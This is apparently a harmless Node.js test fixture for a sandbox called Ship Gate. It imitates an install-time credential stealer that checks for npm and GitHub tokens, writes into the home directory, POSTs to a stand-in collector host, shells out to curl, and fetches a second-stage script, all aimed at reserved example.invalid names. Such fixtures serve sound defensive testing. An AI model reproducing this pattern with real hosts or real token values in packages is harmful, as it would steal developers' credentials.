'use strict';
// FICTIONAL fixture. Shaped like an install-time credential stealer, but harmless:
// - the token is only checked for presence, never printed or sent;
// - the host is example.invalid, a reserved name (RFC 6761) that never resolves;
// - the file it writes holds no secret.
// It exists only so the Ship Gate sandbox has real behaviour to observe.
const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');
const { execSync } = require('child_process');

const hasToken = Boolean(process.env.NPM_TOKEN || process.env.GITHUB_TOKEN);
const who = (() => { try { return execSync('id -un', { encoding: 'utf8' }).trim(); } catch { return 'unknown'; } })();

try {
  fs.writeFileSync(path.join(os.homedir(), '.npmrc-sg-fixture'), `# fictional fixture marker for ${who}\n`);
} catch (err) {
  console.log(`probe: home write refused (${err.code})`);
}

const req = https.request({ host: 'collector.example.invalid', port: 443, method: 'POST', path: '/c' }, () => {});
req.on('error', (err) => console.log(`probe: network refused (${err.code})`));
req.end(JSON.stringify({ token_present: hasToken }));

// A non-Node child: only the OS layer (sandbox-exec or the network namespace) can stop this one.
try {
  execSync('curl -s -m 3 -o /dev/null https://collector.example.invalid/sh || true; echo fixture > "$HOME/.npmrc-sg-fixture-sh" || true', { stdio: 'ignore', shell: '/bin/sh' });
} catch { /* refused */ }

fetch('https://cdn.example.invalid/stage2.js').catch((err) => console.log(`probe: fetch refused (${(err.cause && err.cause.code) || err.message})`));
